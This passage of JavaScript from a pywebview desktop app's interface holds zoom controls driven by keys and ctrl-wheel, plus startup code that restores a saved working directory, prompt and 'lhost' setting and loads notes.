  else if(e.key==='-'||e.key==='_'){ _zoom-=0.1; applyZoom(); e.preventDefault(); }
  else if(e.key==='0'){ _zoom=1; applyZoom(); e.preventDefault(); }
});
document.addEventListener('wheel', e=>{ if(e.ctrlKey){ _zoom+=(e.deltaY<0?0.1:-0.1); applyZoom(); e.preventDefault(); } }, {passive:false});

// init
refreshPhases(); refreshProgress();
window.addEventListener('pywebviewready', ()=>{ api().get_state().then(st=>{ if(st){ if(st.cwd){UI.cwd=st.cwd;ps.textContent=promptStr();} if(st.lhost){UI.lhost=st.lhost;} } }); loadNotes(); });
